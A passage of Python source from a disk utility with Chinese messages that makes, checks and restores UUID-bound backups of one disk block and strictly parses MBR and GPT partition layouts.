    if not header['identity_key'] or len(header['identity_key']) > 256:
        raise ValueError('备份稳定标识字段无效')
    if header['id_source'] not in ('uuid', 'serial'):
        raise ValueError('备份介质标识来源无法识别（id_source=%r），已拒绝'
                         % (header['id_source'],))
    if not _is_hex64(header['media_id']):
        raise ValueError('备份介质标识格式错误')
    for k in ('sha256', 'layout_sha256', 'post_sha256', 'payload_sha256', 'header_sha256'):
        if not _is_hex64(header[k]):
            raise ValueError('备份校验值字段 %s 格式错误' % k)
    if header['header_sha256'] != _header_integrity(header):
        raise ValueError('备份头完整性校验失败（头部元数据被修改或损坏）')
    _validate_created(header['created'], header['created_epoch'])
    if header['total_bytes'] <= 0:
        raise ValueError('备份容量字段无效')
    bps = header['bps']
    if bps < 512 or bps > 65536 or (bps & (bps - 1)) != 0:
        raise ValueError('备份块长字段无效：%d' % bps)
    if header['lba'] < 0 or header['sector_offset'] < 0:
        raise ValueError('备份位置字段无效')
    if header['in_sector'] < 0 or header['in_sector'] + 512 > bps:
        raise ValueError('备份块内偏移字段无效')
    if header['data_len'] < 512 or header['data_len'] != bps:
        raise ValueError('备份数据长度与块长不符')
    return header


def build_backup_bytes(data, info, lba, in_sector, sector_offset, device,
                       layout_sha256, post_sha256, payload_sha256,
                       created=None, created_epoch=None):
    media_id = info.get('media_id') or media_identity(info)
    if not media_id:
        raise ValueError('无法确定介质标识（缺少型号/UUID/容量），已中止')
    if (info.get('id_source') or identity_strength(info)) != 'uuid':
        raise ValueError('介质标识不足（缺少 UUID），无法生成可靠备份')
    identity_key = _norm_uuid(info.get('uuid'))
    if not identity_key:
        raise ValueError('该盘缺少可规范化的可靠 UUID，无法生成带稳定标识的备份')
    data = bytes(data)
    if created is None or created_epoch is None:
        created, created_epoch = _now_fields()
    header = {
        'format': BACKUP_FORMAT,
        'identity_key': identity_key,
        'media_id': media_id,
        # 显示名称（model 的 diskN 回退）与身份分离：备份名称只记录真实 MediaName，缺失留空
        'media_name': _current_media_name(info),
        'id_source': str(info.get('id_source') or identity_strength(info)),
        'total_bytes': int(info['total_bytes']),
        'bps': int(info['bps']),
        'lba': int(lba),
        'in_sector': int(in_sector),
        'sector_offset': int(sector_offset),
        'created': created,
        'created_epoch': int(created_epoch),
        'sha256': _sha256_hex(data),
        'data_len': len(data),
        'device': str(device),
        'layout_sha256': str(layout_sha256),
        'post_sha256': str(post_sha256),
        'payload_sha256': str(payload_sha256),
    }
    header['header_sha256'] = _header_integrity(header)
    _validate_header_types(header)
    return (BACKUP_MAGIC
            + json.dumps(header, ensure_ascii=False, sort_keys=True).encode('utf-8')
            + b'\n' + data)


def parse_backup(raw: bytes):
    """严格解析 v6 原始备份；旧版 v2/v3/v4/v5 明确拒绝并说明版本差异。"""
    if not isinstance(raw, (bytes, bytearray)):
        raise ValueError('备份内容类型错误')
    raw = bytes(raw)
    for magic, fmt in ((BACKUP_MAGIC_V2, BACKUP_FORMAT_V2),
                       (BACKUP_MAGIC_V3, BACKUP_FORMAT_V3),
                       (BACKUP_MAGIC_V4, BACKUP_FORMAT_V4),
                       (BACKUP_MAGIC_V5, BACKUP_FORMAT_V5)):
        if raw.startswith(magic):
            raise ValueError(_old_format_error(fmt))
    if not raw.startswith(BACKUP_MAGIC):
        raise ValueError('未识别的备份格式（缺少 TRSBAK6 头，可能是更旧版本或残缺文件）')
    rest = raw[len(BACKUP_MAGIC):]
    nl = rest.find(b'\n')
    if nl <= 0:
        raise ValueError('备份文件头残缺')
    try:
        header = json.loads(rest[:nl].decode('utf-8'))
    except Exception as e:
        raise ValueError('备份文件头无法解析：%s' % e)
    _validate_header_types(header)
    data = rest[nl + 1:]
    if header['data_len'] != len(data):
        raise ValueError('备份数据长度不符（文件 %d 字节，头记录 %d）'
                         % (len(data), header['data_len']))
    if not data:
        raise ValueError('备份数据为空')
    if header['sha256'] != _sha256_hex(data):
        raise ValueError('备份校验值不符（文件损坏）')
    return header, data


def _validate_backup_record(header, data):
    """复验 header/data 的类型、摘要与长度（恢复入口必须通过）。"""
    _validate_header_types(header)
    if not isinstance(data, (bytes, bytearray)):
        raise ValueError('备份数据格式错误')
    data = bytes(data)
    if len(data) != header['data_len'] or len(data) != header['bps']:
        raise ValueError('备份数据长度 %d 与头记录/块长 %d 不符' % (len(data), header['bps']))
    if _sha256_hex(data) != header['sha256']:
        raise ValueError('备份校验值不符（数据与头不一致）')
    return data


def _current_media_name(info):
    """真实介质名称（缺失时留空，不用 diskN 等显示回退值参与身份/恢复校验）。"""
    return str(info.get('media_name') or '').strip()


def _media_name_matches(header, info):
    """名称缺失时名称不作为校验条件；当前盘有名称时要求备份名称一致（强身份/几何另行校验）。"""
    cur = _current_media_name(info)
    if not cur:
        return True
    return header.get('media_name') == cur


def validate_backup_for_disk(header, data, info, lba, in_sector, sector_offset):
    cur_source = info.get('id_source') or identity_strength(info)
    cur_key = _norm_uuid(info.get('uuid'))
    if not cur_key:
        raise ValueError('无法确定当前盘的可靠规范化 UUID，拒绝恢复')
    if cur_source != 'uuid':
        raise ValueError('当前盘介质标识不足（缺少 UUID，仅型号+容量+块长相同），'
                         '无法唯一确认属于当前盘，拒绝恢复')
    data = _validate_backup_record(header, data)
    if header.get('id_source') != 'uuid':
        raise ValueError('备份介质标识不足（缺少 UUID），拒绝恢复')
    if header.get('identity_key') != cur_key:
        raise ValueError('备份不属于当前盘（规范化稳定 UUID 不匹配），拒绝恢复')
    if not _media_name_matches(header, info):
        raise ValueError('备份介质名称与当前盘不一致，拒绝恢复')
    if header['total_bytes'] != int(info['total_bytes']):
        raise ValueError('备份容量与当前盘不符（备份 %d，当前 %d 字节），拒绝恢复'
                         % (header['total_bytes'], int(info['total_bytes'])))
    if header['bps'] != int(info['bps']):
        raise ValueError('备份块长与当前盘不符（备份 %d，当前 %d 字节），拒绝恢复'
                         % (header['bps'], int(info['bps'])))
    if len(data) != int(info['bps']):
        raise ValueError('备份数据长度 %d 与当前块长 %d 不符，拒绝恢复'
                         % (len(data), int(info['bps'])))
    if (header['lba'] != lba or header['in_sector'] != in_sector
            or header['sector_offset'] != sector_offset):
        raise ValueError('备份位置与当前盘几何不符（备份 LBA %d，当前 LBA %d），拒绝恢复'
                         % (header['lba'], lba))
    return True

class _DiskLock:
    """设备级共享锁（/tmp 下按介质标识加 flock），跨用户/HOME 生效，覆盖复核/变更/验证/回退。"""
    def __init__(self, info: dict):
        key = info.get('media_id') or ''
        if not key:
            raise IOError('无法确定介质标识，无法加锁')
        self.path = os.path.join(LOCK_DIR, '.lock_%s.lock' % key)
        self.fd = -1

    def __enter__(self):
        import fcntl
        try:
            os.makedirs(LOCK_DIR, exist_ok=True)
            try:
                os.chmod(LOCK_DIR, 0o1777)
            except OSError:
                pass
            try:
                fd = os.open(self.path, os.O_CREAT | os.O_RDWR, 0o666)
            except OSError:
                fd = os.open(self.path, os.O_RDONLY)
            try:
                os.chmod(self.path, 0o666)
            except OSError:
                pass
        except OSError as e:
            raise IOError('无法创建设备级锁文件（%s）' % e)
        if fd < 0:
            raise IOError('无法打开设备级锁文件')
        try:
            fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
        except OSError:
            try:
                os.close(fd)
            finally:
                self.fd = -1
            raise IOError('该盘正在被另一个写盘/备份/恢复操作占用，请稍后重试')
        self.fd = fd
        return self

    def __exit__(self, exc_type, exc, tb):
        if self.fd >= 0:
            import fcntl
            try:
                fcntl.flock(self.fd, fcntl.LOCK_UN)
            finally:
                os.close(self.fd)
                self.fd = -1


def _scan_backup_files(root: str = None):
    """枚举 *.bak（.old* 不匹配）。明确不存在返回空；不可列出/权限错误抛错。"""
    if root is None:
        root = backup_root(create=False)
    try:
        names = os.listdir(root)
    except FileNotFoundError:
        return []
    except OSError as e:
        if e.errno in (errno.EACCES, errno.EPERM):
            raise BackupAccessError('共享备份目录无权限列出（%s）：%s' % (root, _err_text(e)))
        raise IOError('无法枚举备份目录（%s）：%s' % (root, _err_text(e)))
    return [os.path.join(root, n) for n in sorted(names) if n.endswith('.bak')]


def _non_target_equal(a: bytes, b: bytes, in_sector: int) -> bool:
    if len(a) != len(b):
        return False
    return (a[:in_sector] == b[:in_sector]
            and a[in_sector + 512:] == b[in_sector + 512:])


def _classify_backup_record(info, header, data):
    """v6：先按规范化稳定标识判归属，再分别核对几何与名称；无法排除同盘返回 uncertain。"""
    cur_key = _norm_uuid(info.get('uuid'))
    if (info.get('id_source') or identity_strength(info)) != 'uuid' or not cur_key:
        return 'uncertain', '当前盘缺少可靠规范化 UUID'
    if header.get('id_source') != 'uuid':
        return 'uncertain', ('备份介质标识来源（%s）与当前盘不一致，无法判断是否属于本盘'
                             % header.get('id_source'))
    hkey = header.get('identity_key')
    if not isinstance(hkey, str) or not hkey:
        return 'uncertain', '备份缺少规范化稳定标识，无法判断是否属于本盘'
    if hkey != cur_key:
        return 'other', ''
    if not _media_name_matches(header, info):
        return 'uncertain', '同一稳定标识的备份介质名称与当前盘不一致，请人工核对'
    bps = int(info['bps'] or 512)
    sector_off, in_sector, lba = _payload_offset(int(info['total_bytes']), bps)
    if (header.get('total_bytes') != int(info['total_bytes'])
            or header.get('bps') != bps
            or header.get('lba') != lba
            or header.get('in_sector') != in_sector
            or header.get('sector_offset') != sector_off):
        return 'uncertain', '同一稳定标识的备份几何/位置与当前盘不一致，请人工核对'
    return 'same', ''


_LEGACY_MAGIC_FORMATS = (
    (BACKUP_MAGIC_V2, BACKUP_FORMAT_V2),
    (BACKUP_MAGIC_V3, BACKUP_FORMAT_V3),
    (BACKUP_MAGIC_V4, BACKUP_FORMAT_V4),
    (BACKUP_MAGIC_V5, BACKUP_FORMAT_V5),
)
_STRUCTURED_BACKUP_MARKERS = (
    b'"format"', b'trs-bak-', b'"header_sha256"', b'"identity_key"',
    b'"media_id"', b'"data_len"', b'"layout_sha256"', b'"sha256"',
)
_V6_ONLY_HEADER_KEYS = ('identity_key', 'header_sha256')
_LEGACY_BASE_STR_KEYS = ('media_id', 'media_name', 'id_source', 'created', 'sha256', 'device')
_LEGACY_BASE_INT_KEYS = ('total_bytes', 'bps', 'lba', 'in_sector', 'sector_offset', 'data_len')
_LEGACY_LAYOUT_KEYS = ('layout_sha256', 'post_sha256', 'payload_sha256')
_LEGACY_CHAIN_KEYS = ('record_id', 'chain_id', 'prev_record_id', 'prev_sha256')


def _legacy_geometry_valid(header) -> bool:
    """旧备份几何字段相互一致：与 N-2 载荷位置公式一致，且块内偏移不越界。"""
    total = header['total_bytes']
    bps = header['bps']
    lba = header['lba']
    ins = header['in_sector']
    so = header['sector_offset']
    dl = header['data_len']
    if bps < 512 or bps > 65536 or (bps & (bps - 1)) != 0:
        return False
    if total <= 0 or total < bps or total < 1024:
        return False
    if lba < 0 or so < 0 or ins < 0 or ins > bps - 512:
        return False
    off = (total // 512 - 2) * 512
    if off < 0:
        return False
    exp_so = (off // bps) * bps
    if so != exp_so or ins != off - exp_so or lba != exp_so // bps:
        return False
    return dl == bps


def _legacy_header_valid(header, fmt) -> bool:
    """按版本校验旧备份头：必填字段齐全、值类型/版本字段不冲突、几何一致。"""
    if not isinstance(header, dict) or header.get('format') != fmt:
        return False
    if any(k in header for k in _V6_ONLY_HEADER_KEYS):
        return False
    for k in _LEGACY_BASE_STR_KEYS:
        if k not in header or not isinstance(header[k], str):
            return False
    for k in _LEGACY_BASE_INT_KEYS:
        if k not in header or not _is_int(header[k]):
            return False
    if not header['media_id'] or not _is_hex64(header['sha256']):
        return False
    if fmt == BACKUP_FORMAT_V2:
        # 最早的 v2 无 kind/布局字段，后续 v2 样本带 kind/布局；两者均保留必须字段检查
        if any(k in header for k in ('record_id', 'chain_id', 'prev_record_id',
                                     'prev_sha256', 'status', 'identity_key', 'header_sha256')):
            return False
        if header.get('kind') not in ('original', 'snapshot'):
            return False
        if header['id_source'] not in ('', 'uuid', 'serial', 'attributes'):
            return False
        if 'created_epoch' in header and (not _is_int(header['created_epoch'])
                                          or header['created_epoch'] <= 0):
            return False
        if any(k in header for k in _LEGACY_LAYOUT_KEYS):
            if any(not isinstance(header.get(k), str) or not _is_hex64(header.get(k))
                   for k in _LEGACY_LAYOUT_KEYS):
                return False
    elif fmt == BACKUP_FORMAT_V3:
        if any(k in header for k in ('status', 'identity_key', 'header_sha256')):
            return False
        if header['id_source'] not in ('uuid', 'serial'):
            return False
        if not _is_int(header.get('created_epoch')) or header['created_epoch'] <= 0:
            return False
        for k in _LEGACY_LAYOUT_KEYS:
            if not isinstance(header.get(k), str) or not _is_hex64(header[k]):
                return False
        if header.get('kind') not in ('original', 'snapshot'):
            return False
        for k in _LEGACY_CHAIN_KEYS:
            if not isinstance(header.get(k), str):
                return False
    elif fmt == BACKUP_FORMAT_V4:
        if any(k in header for k in ('identity_key', 'header_sha256')):
            return False
        if header['id_source'] not in ('uuid', 'serial'):
            return False
        if not _is_int(header.get('created_epoch')) or header['created_epoch'] <= 0:
            return False
        for k in _LEGACY_LAYOUT_KEYS:
            if not isinstance(header.get(k), str) or not _is_hex64(header[k]):
                return False
        if header.get('kind') not in ('original', 'snapshot'):
            return False
        for k in _LEGACY_CHAIN_KEYS:
            if not isinstance(header.get(k), str):
                return False
        if header.get('status') not in ('prepared', 'confirmed'):
            return False
    elif fmt == BACKUP_FORMAT_V5:
        if any(k in header for k in ('kind', 'record_id', 'chain_id', 'prev_record_id',
                                     'prev_sha256', 'status', 'identity_key', 'header_sha256')):
            return False
        if header['id_source'] not in ('uuid', 'serial'):
            return False
        if not _is_int(header.get('created_epoch')) or header['created_epoch'] <= 0:
            return False
        for k in _LEGACY_LAYOUT_KEYS:
            if not isinstance(header.get(k), str) or not _is_hex64(header[k]):
                return False
    else:
        return False
    return _legacy_geometry_valid(header)


def _legacy_backup_valid(raw: bytes) -> bool:
    """旧魔数必须与可解析头里的 format 相符、版本必填字段与几何关系完整一致、数据摘要正确。
    魔数与头矛盾、残缺、含 v6 专属字段、字段/几何不一致或摘要不符均不算旧件。"""
    for magic, fmt in _LEGACY_MAGIC_FORMATS:
        if not raw.startswith(magic):
            continue
        rest = raw[len(magic):]
        nl = rest.find(b'\n')
        if nl <= 0:
            return False
        try:
            header = json.loads(rest[:nl].decode('utf-8'))
        except Exception:
            return False
        if not _legacy_header_valid(header, fmt):
            return False
        data = rest[nl + 1:]
        if len(data) != header['data_len']:
            return False
        return _sha256_hex(data) == header['sha256'].lower()
    return False


def _is_legacy_or_bare_backup(raw: bytes) -> bool:
    """仅旧魔数与可解析格式相符且结构完整时才算旧件；符合历史整块长度（512..65536 的
    2 的幂）且无明确结构化备份痕迹的才归裸件；矛盾/残缺/损坏一律不当作旧件（归 uncertain）。"""
    if _legacy_backup_valid(raw):
        return True
    if raw.startswith(b'TRSBAK'):
        return False
    for marker in _STRUCTURED_BACKUP_MARKERS:
        if marker in raw:
            return False
    n = len(raw)
    return 512 <= n <= 65536 and (n & (n - 1)) == 0


def _scan_backup_records(info):
    """完整扫描当前备份目录：目录/不可读/损坏 v6 候选归 uncertain；
    任何旧版本（v2/v3/v4/v5）或裸 .bak 仅记录为 legacy_files（不参与候选计数、不自动改动）。"""
    res = dict(scan_error='', scan_denied=False, files=[], same=[], legacy_files=[],
               uncertain=[], other=0)
    try:
        files = _scan_backup_files()
    except BackupAccessError as e:
        res['scan_error'] = str(e); res['scan_denied'] = True; return res
    except Exception as e:
        res['scan_error'] = str(e); return res
    res['files'] = files
    for path in files:
        try:
            with open(path, 'rb') as f:
                raw = f.read()
        except Exception as e:
            res['uncertain'].append((path, '无法读取备份文件：%s' % _err_text(e)))
            continue
        if not raw.startswith(BACKUP_MAGIC):
            if _is_legacy_or_bare_backup(raw):
                res['legacy_files'].append((path, '旧版/裸备份不兼容'))
            else:
                res['uncertain'].append((path, '未知格式/残缺或魔数与头矛盾（非可识别旧版或裸块）'))
            continue
        try:
            header, data = parse_backup(raw)
            _validate_backup_record(header, data)
        except Exception as e:
            res['uncertain'].append((path, str(e)))
            continue
        cls, reason = _classify_backup_record(info, header, bytes(data))
        if cls == 'same':
            res['same'].append((path, header, bytes(data), bytes(raw)))
        elif cls == 'uncertain':
            res['uncertain'].append((path, reason))
        else:
            res['other'] += 1
    return res


def _publish_backup_blob(root: str, base: str, raw: bytes):
    """原子发布 0600 私有备份文件并完整回读校验；失败不留 tmp/最终文件。"""
    tmp = None
    final_path = None
    created_final = False
    fd = -1
    try:
        fd, tmp = tempfile.mkstemp(dir=root, prefix=base + '.', suffix='.tmp')
        with os.fdopen(fd, 'wb') as f:
            fd = -1
            os.chmod(tmp, 0o600)
            if (os.stat(tmp).st_mode & 0o077) != 0:
                raise IOError('无法将备份临时文件限制为仅属主可读写')
            f.write(raw)
            f.flush()
            os.fsync(f.fileno())
        with open(tmp, 'rb') as f:
            back = f.read()
        if back != raw:
            raise IOError('备份文件回读内容不一致')
        parse_backup(back)
        n = 0
        while True:
            name = base + ('' if n == 0 else '_%d' % n) + '.bak'
            candidate = os.path.join(root, name)
            try:
                os.link(tmp, candidate)
                final_path = candidate
                created_final = True
                break
            except FileExistsError:
                n += 1
                if n > 10000:
                    raise IOError('无法生成不重名的备份文件名')
        os.unlink(tmp)
        tmp = None
        with open(final_path, 'rb') as f:
            back2 = f.read()
        if back2 != raw:
            raise IOError('备份文件落盘后校验不一致')
        if (os.stat(final_path).st_mode & 0o077) != 0:
            raise IOError('备份文件权限不是仅属主可读写')
        return final_path
    except Exception:
        if fd >= 0:
            try:
                os.close(fd)
            except OSError:
                pass
        if tmp and os.path.exists(tmp):
            try:
                os.remove(tmp)
            except Exception:
                pass
        if created_final and final_path and os.path.exists(final_path):
            try:
                os.remove(final_path)
            except Exception:
                pass
        raise


def backup_usage(info: dict, layout_sha: str = None, deferred_ok: bool = False):
    """写前/预检使用的备份占用状态：
    none / needs_confirm / layout_changed / ambiguous / uncertain / dir_error /
    needs_elevated_check；legacy_files 仅提示发现旧版文件（不计入候选/已有备份）。"""
    scan = _scan_backup_records(info)
    if scan['scan_error']:
        reason = scan['scan_error'] + '；无法确认是否已有原始备份，请人工核对'
        if scan.get('scan_denied') and deferred_ok:
            return dict(state='needs_elevated_check', reason=reason, backups=[],
                        legacy_files=[])
        return dict(state='dir_error', reason=reason, backups=[], legacy_files=[])
    legacy_files = [p for p, _ in scan['legacy_files']]
    if scan['uncertain']:
        detail = '；'.join('%s：%s' % (os.path.basename(p), r) for p, r in scan['uncertain'][:5])
        return dict(state='uncertain',
                    reason='备份目录存在无法核实或损坏的候选（%s），请人工核对' % detail,
                    backups=[], legacy_files=legacy_files)
    same = scan['same']
    if not same:
        reason = ''
        if legacy_files:
            reason = ('未发现合格 v6 备份；发现旧版备份不兼容，已保留旧件（未删除/改写），'
                      '请人工核对；重新制作备份只能备份当前盘面、无法找回历史内容；发现的旧文件：'
                      + '、'.join(legacy_files))
        return dict(state='none', reason=reason, backups=[], legacy_files=legacy_files)
    legacy_note = ''
    if legacy_files:
        legacy_note = ('；另发现旧版文件（不参与候选/计数，已保留未改动）：'
                       + '、'.join(legacy_files))
    if len(same) > 1:
        return dict(state='ambiguous',
                    reason='该盘存在多份原始备份（%d 份），无法确定覆盖哪一份，请先人工核对%s'
                           % (len(same), legacy_note),
                    backups=[], legacy_files=legacy_files)
    path, header, data, raw = same[0]
    if layout_sha is not None and header.get('layout_sha256') != layout_sha:
        return dict(state='layout_changed',
                    reason='该盘已有原始备份，但当前磁盘布局与备份时不一致，需要人工核对；'
                           '覆盖原始备份需显式 --overwrite-backup / 界面明确确认（未修改原盘）'
                           + legacy_note,
                    backups=same, candidate=_backup_candidate_token(header),
                    legacy_files=legacy_files)
    return dict(state='needs_confirm',
                reason='该盘已有原始备份，请先恢复或确认用途；覆盖原始备份需显式 '
                       '--overwrite-backup / 界面明确确认（未修改原盘）' + legacy_note,
                backups=same, candidate=_backup_candidate_token(header),
                legacy_files=legacy_files)


def _rename_noreplace(src: str, dst: str):
    """同目录原子且拒绝覆盖的移动：目标已存在抛 FileExistsError；失败不产生半成品。"""
    import ctypes
    try:
        libc = ctypes.CDLL(None, use_errno=True)
    except Exception as e:
        raise OSError(errno.ENOTSUP, '无法加载 C 运行库：%s' % _err_text(e))
    src_b = os.fsencode(src)
    dst_b = os.fsencode(dst)
    ctypes.set_errno(0)
    if sys.platform == 'darwin':
        fn = getattr(libc, 'renamex_np', None)
        if fn is None:
            raise OSError(errno.ENOTSUP, '当前 macOS 缺少 renamex_np，无法原子无覆盖归档')
        fn.argtypes = [ctypes.c_char_p, ctypes.c_char_p, ctypes.c_uint]
        fn.restype = ctypes.c_int
        rc = fn(src_b, dst_b, 0x00000004)  # RENAME_EXCL
    elif sys.platform.startswith('linux'):
        fn = getattr(libc, 'renameat2', None)
        if fn is None:
            raise OSError(errno.ENOTSUP, '当前 Linux 缺少 renameat2，无法原子无覆盖归档')
        fn.argtypes = [ctypes.c_int, ctypes.c_char_p, ctypes.c_int,
                       ctypes.c_char_p, ctypes.c_uint]
        fn.restype = ctypes.c_int
        rc = fn(-100, src_b, -100, dst_b, 1)  # AT_FDCWD, RENAME_NOREPLACE
    else:
        raise OSError(errno.ENOTSUP, '当前系统不支持同目录原子无覆盖移动归档')
    if rc == 0:
        return
    err = ctypes.get_errno()
    if err == errno.EEXIST:
        raise FileExistsError(err, os.strerror(err), src, None, dst)
    raise OSError(err, os.strerror(err), src, None, dst)


def _archive_backup_old(path: str) -> str:
    """同目录原子且拒绝覆盖地移动到 .old/.old.N（冲突递增编号），不再 link 后 unlink 产生丢件窗口。"""
    os.chmod(path, 0o600)
    if (os.stat(path).st_mode & 0o777) != 0o600:
        raise OSError('无法限制待归档备份权限为仅属主可读写')
    n = 0
    while True:
        candidate = path + '.old' + ('' if n == 0 else '.%d' % n)
        try:
            _rename_noreplace(path, candidate)
            return candidate
        except FileExistsError:
            n += 1
            if n > 10000:
                raise OSError('无法生成不重名的归档文件名')
        except OSError as e:
            raise OSError('原子移动归档失败（%s）：%s' % (candidate, _err_text(e)))


def save_backup(data, info, lba, in_sector, sector_offset, device,
                layout_sha256, post_sha256, payload_sha256):
    """把唯一原始备份原子写入（0600 私有）并完整回读校验；失败不修改原盘。"""
    raw = build_backup_bytes(data, info, lba, in_sector, sector_offset, device,
                             layout_sha256, post_sha256, payload_sha256)
    try:
        root = backup_root()
        tag = os.path.basename(info['node'])
        base = '%s_LBA%d_%s' % (tag, lba, time.strftime('%Y%m%d_%H%M%S'))
        final_path = _publish_backup_blob(root, base, raw)
        header, bdata = parse_backup(raw)
        if bdata != bytes(data):
            raise IOError('备份内容校验不一致')
        return os.path.basename(final_path), final_path, header
    except Exception as e:
        raise IOError('备份原扇区失败，已中止写入（未修改原盘）：%s' % _err_text(e))


def find_backup_for_disk(dev, info=None):
    """自动恢复：完整扫描并按规范化稳定标识确定唯一 v6 候选，再校验布局、盘面与摘要；
    旧版本/裸 .bak 不参与候选，仅在无候选时列出路径并提示重新制作；0/多份/不确定均人工核对。"""
    info = info or disk_info(dev)
    bps = int(info['bps'] or 512)
    sector_off, in_sector, lba = _payload_offset(int(info['total_bytes']), bps)
    if not _norm_uuid(info.get('uuid')):
        raise ValueError('当前盘缺少可靠规范化 UUID，无法自动确定备份，请人工核对')
    scan = _scan_backup_records(info)
    if scan['scan_error']:
        raise ValueError('无法扫描备份目录（%s）；无法自动确定备份，请人工核对' % scan['scan_error'])
    if scan['uncertain']:
        detail = '；'.join('%s：%s' % (os.path.basename(p), r) for p, r in scan['uncertain'][:5])
        raise ValueError('无法自动确定备份：备份目录存在无法核实/损坏的候选（%s），'
                         '请人工核对；绝不按时间、随机数或内容特征猜测' % detail)
    same = scan['same']
    if not same:
        if scan['legacy_files']:
            raise ValueError('未发现合格 v6 备份；旧版备份不兼容，已保留旧件（未自动删除或改写），'
                             '请人工核对；重新制作备份只能备份当前盘面、无法找回历史内容；'
                             '发现的旧文件：' + '、'.join(p for p, _ in scan['legacy_files']))
        raise ValueError('没有找到该盘的原始扇区备份；无法自动确定备份，请人工核对')
    if len(same) > 1:
        raise ValueError('无法自动确定备份：找到 %d 份候选原始备份，请人工核对；'
                         '绝不按时间、随机数或内容特征猜测' % len(same))
    path, header, data, _raw = same[0]
    try:
        validate_backup_for_disk(header, data, info, lba, in_sector, sector_off)
    except Exception as e:
        raise ValueError('找到的唯一候选备份校验失败（%s）；无法自动确定备份，请人工核对' % e)
    fcur, errs = _open_disk_read(info)
    if fcur is None:
        raise ValueError('无法读取当前盘面核对备份（%s）；无法自动确定备份，请人工核对'
                         % '；'.join(errs))
    try:
        with fcur:
            fcur.seek(sector_off)
            cur = fcur.read(bps)
        if len(cur) != bps:
            raise ValueError('读取当前目标块失败（%d/%d 字节）；无法自动确定备份，请人工核对'
                             % (len(cur), bps))
    except ValueError:
        raise
    except Exception as e:
        raise ValueError('读取当前盘面失败（%s）；无法自动确定备份，请人工核对' % _err_text(e))
    lay_obj, _ = _layout_snapshot(info, override=(sector_off, in_sector, data))
    if not lay_obj or not lay_obj.get('valid') or lay_obj['fingerprint'] != header['layout_sha256']:
        raise ValueError('找到的唯一候选备份但当前磁盘布局与备份记录不一致；'
                         '无法自动确定备份，请人工核对')
    meta_desc = _layout_meta_overlap(lay_obj, sector_off, bps)
    if meta_desc:
        raise ValueError('找到的备份目标区落在 %s，本版本禁止恢复覆盖 GPT 元数据的备份；'
                         '无法自动确定备份，请人工核对' % meta_desc)
    post_err = verify_post_state(header, data, cur, in_sector, bps)
    if post_err:
        raise ValueError('%s；无法自动确定备份，请人工核对' % post_err)
    return path, header, data


# ─────────────────── 布局严格解析 / 空闲判定 / 指纹 ───────────────────
def _le16(b, o):
    return struct.unpack_from('<H', b, o)[0]


def _le32(b, o):
    return struct.unpack_from('<I', b, o)[0]


def _le64(b, o):
    return struct.unpack_from('<Q', b, o)[0]


def _is_zero(b: bytes) -> bool:
    return all(x == 0 for x in b)


def _crc32(data) -> int:
    return zlib.crc32(bytes(data)) & 0xFFFFFFFF


def _check_gpt_header(hdr, bps: int, label: str) -> str:
    if not hdr or len(hdr) != bps or hdr[:8] != b'EFI PART':
        return 'GPT %s无效' % label
    hsize = _le32(hdr, 12)
    if hsize < 92 or hsize > bps:
        return 'GPT %s长度无效' % label
    tmp = bytearray(hdr[:hsize])
    tmp[16:20] = b'\x00\x00\x00\x00'
    if _crc32(tmp) != _le32(hdr, 16):
        return 'GPT %s CRC 校验失败' % label
    return ''


def analyze_layout(block0, read_block, total_bytes: int, bps: int):
    """严格解析 MBR/GPT 布局（MBR 分区 LBA 按设备逻辑块计，保留独立 512 字节目标偏移语义）；
    校验状态位、表项、交叠、越界、逻辑块边界、GPT GUID/CRC/主备一致与无溢出范围。
    返回 dict(valid, error, fingerprint, ranges=[(start,end,is_meta,desc)])。"""
    res = dict(valid=False, error='', fingerprint='', ranges=[])
    if not block0 or len(block0) != bps:
        res['error'] = '读不到首块'; return res
    if bps < 512 or bps > 65536 or (bps & (bps - 1)) != 0:
        res['error'] = '块长无效'; return res
    if total_bytes <= 0 or total_bytes % bps != 0:
        res['error'] = '磁盘容量无效'; return res
    total_blocks = total_bytes // bps
    if len(block0) < 512 or block0[510:512] != b'\x55\xaa':
        res['error'] = '首块无有效分区表签名'; return res
    entries = []
    for i in range(4):
        off = 446 + i * 16
        status = block0[off]
        ptype = block0[off + 4]
        start = _le32(block0, off + 8)
        count = _le32(block0, off + 12)
        if status not in (0x00, 0x80):
            res['error'] = 'MBR 表项状态位无效（0x%02x）' % status; return res
        if ptype == 0:
            if start != 0 or count != 0:
                res['error'] = 'MBR 空表项残留非零起始/扇区数'; return res
            continue
        if start == 0 or count == 0:
            res['error'] = 'MBR 表项残缺（类型 0x%02x，起始 %d，块数 %d）' % (ptype, start, count); return res
        if start >= total_blocks or count > total_blocks - start:
            res['error'] = 'MBR 分区越界（起始块 %d，块数 %d，磁盘 %d 块）' % (start, count, total_blocks); return res
        a = start * bps
        b = (start + count) * bps
        entries.append((ptype, start, count, a, b))
    if not entries:
        res['error'] = '无有效分区表项（空/无效 MBR）'; return res
    for i in range(len(entries)):
        for j in range(i + 1, len(entries)):
            if entries[i][3] < entries[j][4] and entries[j][3] < entries[i][4]:
                res['error'] = 'MBR 分区存在交叠'; return res
    has_gpt = any(e[0] == 0xEE for e in entries)
    if not has_gpt:
        ph = read_block(1)
        bh = read_block(total_blocks - 1)
        if not ph or len(ph) != bps:
            res['error'] = 'GPT 主头探测块读取失败（LBA 1 不足 %d 字节），布局未知/禁止变更' % bps
            return res
        if not bh or len(bh) != bps:
            res['error'] = 'GPT 备份头探测块读取失败（末块不足 %d 字节），布局未知/禁止变更' % bps
            return res
        if ph[:8] == b'EFI PART' or bh[:8] == b'EFI PART':
            res['error'] = '检测到 GPT 主/备头但 MBR 保护分区缺失或类型损坏，布局冲突'
            return res
    if has_gpt:
        if len(entries) != 1:
            res['error'] = 'GPT 保护分区与其它 MBR 表项矛盾'; return res
        ptype, start, count, a, b = entries[0]
        expected_prot = min(total_blocks - 1, 0xFFFFFFFF)
        if start != 1 or count != expected_prot:
            res['error'] = 'GPT 保护分区范围异常（起始逻辑块 %d，块数 %d，应为 1/%d）' % (
                start, count, expected_prot); return res
        hdr = read_block(1)
        perr = _check_gpt_header(hdr, bps, '主头')
        if perr:
            res['error'] = perr; return res
        my_lba = _le64(hdr, 24); alt_lba = _le64(hdr, 32)
        first_usable = _le64(hdr, 40); last_usable = _le64(hdr, 48)
        part_lba = _le64(hdr, 72); num = _le32(hdr, 80); esz = _le32(hdr, 84)
        if my_lba != 1 or alt_lba != total_blocks - 1:
            res['error'] = 'GPT 主头 LBA 字段矛盾'; return res
        if num == 0 or num > 4096 or esz < 128 or esz > 1024 or (esz & (esz - 1)) != 0:
            res['error'] = 'GPT 分区项参数无效'; return res
